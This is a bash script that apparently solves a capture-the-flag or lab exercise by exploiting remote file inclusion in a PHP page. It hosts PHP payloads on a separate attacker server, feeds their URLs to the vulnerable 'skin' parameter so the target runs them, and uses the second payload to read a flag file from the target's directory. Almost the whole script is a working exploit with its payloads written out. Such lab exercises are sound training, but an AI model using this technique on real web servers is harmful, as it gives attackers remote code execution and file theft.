#!/usr/bin/env bash
# 17 RFI from a Kali terminal: host PHP as .txt on our server (here: the lab attacker box; on Kali: python3 -m http.server),
# prove execution, read the flag via SCRIPT_FILENAME (__DIR__ would point to OUR server for remote code).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
A=http://localhost:5001; U=http://localhost:5007/theme.php
host() { curl -s -X POST --data-binary "$2" "$A/page/$1" | jq -r .url; }
probe=$(host probe.txt "<?php echo 'RFI-' . (7*6); ?>")
curl -s -G $U --data-urlencode "skin=$probe"; echo "   <- code executed"
read=$(host read.txt "<?php echo file_get_contents(dirname(\$_SERVER['SCRIPT_FILENAME']) . '/rfi_flag.txt'); ?>")
curl -s -G $U --data-urlencode "skin=$read" | tee /tmp/wk/w17; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w17 | head -1)"
